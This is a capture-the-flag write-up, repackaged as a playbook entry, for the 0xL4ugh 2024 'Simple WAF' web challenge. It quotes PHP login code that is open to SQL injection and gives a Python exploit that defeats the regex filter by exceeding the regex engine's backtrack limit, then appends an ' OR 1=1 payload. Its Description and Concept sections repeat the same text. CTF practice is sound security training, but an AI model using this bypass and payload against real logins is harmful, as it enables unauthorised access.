# Simple WAF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9A9CF34FE5D1111E`
> Repository: siunam321/CTF-Writeups
> Original path: 0xL4ugh-CTF-2024/Web/Simple-WAF/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/0xL4ugh-CTF-2024/Web/Simple-WAF/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 0 XL 4 Ugh CTF 2024
**Difficulty:** 

## Description

Solved by: @.h0ps Contributor: @Colonneil 42 solves / 198 points Difficulty: Medium Author: abdoghazy Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Solved by: @.h0ps Contributor: @Colonneil 42 solves / 198 points Difficulty: Medium Author: abdoghazy Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Simple WAF and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Exploitation

## Tools

burpsuite, python, file

## Phases

### enumeration: Enumeration

Home page: In here, we can login as an account. Although this page has 2 links: "Forget password?" and "Sign up", they both return HTTP status "404 Not Found": In the login page, we can try to enter some dummy credentials: When we entered an incorrect credential, it'll pop up an alert box with text "Wrong Creds". Burp Suite HTTP history: When we clicked the "Login" button, it'll send a POST request to / with parameter username, password, and login-submit. In this challenge, we can download a fil

```bash
┌[siunam♥Mercury]-(~/ctf/0xL4ugh-CTF-2024/Web/Simple-WAF)-[2024.02.11|16:06:45(HKT)]
└> file simple_waf_togive.zip
simple_waf_togive.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/0xL4ugh-CTF-2024/Web/Simple-WAF)-[2024.02.11|16:06:48(HKT)]
└> unzip simple_waf_togive.zip
Archive:  simple_waf_togive.zip
  inflating: init.sh
   creating: src/
  inflating: src/db.php
  inflating: src/index.php
  inflating: Dockerfile
  inflating: init.db
```

**Expected:** [...]
if(isset($_POST['login-submit']))
{
    if(!empty($_POST['username'])&&!empty($_POST['password']))
    {
        $username=$_POST['username'];
        $password=<REDACTED_SECRET>'password']);
        if(waf($username))
        {
            die("WAF Block");
        }
        else
        {
            $res = $conn->query("select * from users where username='$username' and password=<REDACTED_SECRET>'");
                                                                    
            if($res->num_rows ===1)
            {
                echo "<REDACTED_FLAG>";
            }
            else
            {
                echo "alert('Wrong Creds')";
            }
    }

    }
    else
    {
        echo "alert('Please Fill All Fields')";
    }
}
[...]
...
[...]
function waf($input)
{
    if(preg_match("/([^a-z])+/s",$input))
    {
        return true;
    }
    else
    {
        return false;
    }
}
[...]

### exploitation: Exploitation

Armed with above information, we can write a simple Python script to send a large valid input, and append our SQL injection payload! Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests

def main():
    url = 'http://{target_ip}:1339/'
    payload = 'A' * 1000001
    payload += '\' OR 1=1-- -'
    data = {
        'username': payload,
        'password': 'foobar',
        'login-submit': ''
    }

    response = requests.post(url, data=data)
    responseText = response.text
    if '0xL4ugh{' not in responseText:
        print('[-] The exploit failed...')
        exit(0)

    flag = responseText.split('\n')[0].strip()
    print(f'[+] The exploit worked! Here\'s the flag:\n{flag}')

if __name__ == '__main__':
    main()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/0xL4ugh-CTF-2024/Web/Simple-WAF)-[2024.02.11|16:49:12(HKT)]
└> python3 exploit.py
[+] The exploit worked! Here's the flag:
<REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `0xL4ugh-CTF-2024/Web/Simple-WAF/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/0xL4ugh-CTF-2024/Web/Simple-WAF/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
